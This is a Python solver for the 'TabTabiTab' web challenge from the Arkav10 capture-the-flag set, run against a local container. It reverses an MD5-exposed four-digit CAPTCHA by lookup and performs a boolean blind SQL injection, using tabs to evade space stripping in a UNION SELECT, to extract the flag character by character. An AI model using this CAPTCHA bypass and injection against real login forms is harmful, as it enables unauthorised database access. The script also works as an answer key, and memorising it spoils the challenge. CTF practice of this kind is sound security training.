#!/usr/bin/env python3
"""TabTabiTab (Arkav10 / Web) — CAPTCHA bypass + boolean SQL injection.

The CAPTCHA is exposed as ``X-CapCapiCap = md5(number)`` for a four-digit
number, so it is trivially recovered.  The username is base64-decoded and all
spaces are stripped before interpolation into SQLite; tabs survive and are
valid SQL whitespace.  A UNION makes login success/failure a boolean oracle over
``fl4gz_1s_h3re``.
"""
import base64
import hashlib
import pathlib
import string
import sys

import requests

REPO = pathlib.Path(__file__).resolve().parents[4]
sys.path.insert(0, str(REPO / ".solver"))
from local_instance import service  # noqa: E402

SRC = REPO / "ctf-archive/Arkav10/ProbsetCTFArkav10-main/warmups/web exploitation/TabTabiTab/src"

MD5 = {hashlib.md5(str(i).encode()).hexdigest(): str(i) for i in range(1000, 10000)}


def main() -> int:
    with service("ctf-tabtabitab-solve", "ctf-tabtabitab:latest", 5000, build=SRC) as port:
        base = f"http://127.0.0.1:{port}"
        s = requests.Session()

        def req(method, url, **kw):
            import time

            last = None
            for _ in range(10):
                try:
                    return s.request(method, url, timeout=10, **kw)
                except requests.RequestException as exc:
                    last = exc
                    time.sleep(0.5)
            raise last

        def captcha() -> str:
            r = req("GET", base + "/login")
            return MD5.get(r.headers.get("X-CapCapiCap", ""), "")

        def b64(text: str) -> str:
            return base64.b64encode(text.encode()).decode()

        def attempt(username: str, password: str) -> str:
            r = req(
                "POST",
                base + "/login",
                data={"username": b64(username), "password": b64(password), "captcha": captcha()},
                allow_redirects=False,
            )
            return r.headers.get("Location", "")

        def oracle(cond: str) -> bool:
            payload = "'\tUNION\tSELECT\t'admin'\tFROM\tfl4gz_1s_h3re\tWHERE\t" + cond + "\t--\t"
            return attempt(payload, "x").endswith("/account")

        print("[+] tautology:", oracle("1=1"))
        print("[+] contradiction:", oracle("1=0"))
        if not oracle("1=1") or oracle("1=0"):
            raise RuntimeError("boolean oracle is not behaving as expected")

        flag = ""
        for pos in range(1, 200):
            found = None
            for ch in string.printable:
                if ch in "'\\\t\r\n":
                    continue
                cond = f"substr((SELECT\tfl4gz\tFROM\tfl4gz_1s_h3re),{pos},1)='{ch}'"
                if oracle(cond):
                    found = ch
                    break
            if found is None:
                break
            flag += found
            print(f"[{pos:02d}] {flag}")
            if found == "}":
                break
        print("FLAG:", flag)
        if not (flag.startswith("ARKAV{") and flag.endswith("}")):
            raise RuntimeError("extraction failed")
        return 0


if __name__ == "__main__":
    raise SystemExit(main())
